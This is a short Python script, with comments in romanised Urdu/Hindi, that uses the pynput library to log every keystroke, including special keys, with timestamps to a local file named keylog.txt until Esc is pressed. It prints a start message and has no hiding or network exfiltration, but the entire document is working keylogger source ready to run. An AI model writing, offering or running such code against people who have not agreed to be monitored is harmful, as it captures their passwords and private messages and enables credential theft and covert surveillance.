import pynput.keyboard
import logging

# Log file ka naam aur format set karein
log_file = "keylog.txt"

logging.basicConfig(filename=log_file, 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def on_press(key):
    try:
        # Alphanumeric keys capture karein
        logging.info(f"Key pressed: {key.char}")
    except AttributeError:
        # Special keys (Space, Enter, etc.) capture karein
        logging.info(f"Special key pressed: {key}")

def on_release(key):
    # 'Esc' dabanay se keylogger ruk jaye ga
    if key == pynput.keyboard.Key.esc:
        return False

print("--- Keylogger Started... Press 'Esc' to stop ---")
print(f"Logging data to: {log_file}")

with pynput.keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
